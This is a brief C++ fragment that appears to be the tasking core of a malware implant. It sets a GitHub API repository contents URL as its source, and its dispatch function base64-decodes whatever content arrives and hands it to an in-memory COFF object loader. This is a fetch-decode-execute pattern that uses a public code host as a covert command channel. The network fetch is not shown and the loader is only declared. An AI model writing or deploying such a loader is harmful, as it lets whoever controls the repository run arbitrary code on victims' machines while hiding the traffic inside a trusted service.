#include <string>
using std::string;
extern string Base64Decode(const string &);
extern void coff_load(const string &, const string &);
const char *source = "https://api.github.com/repos/Example/Queue/contents/";
void dispatch(const string &content) {
    coff_load(Base64Decode(content), "");
}
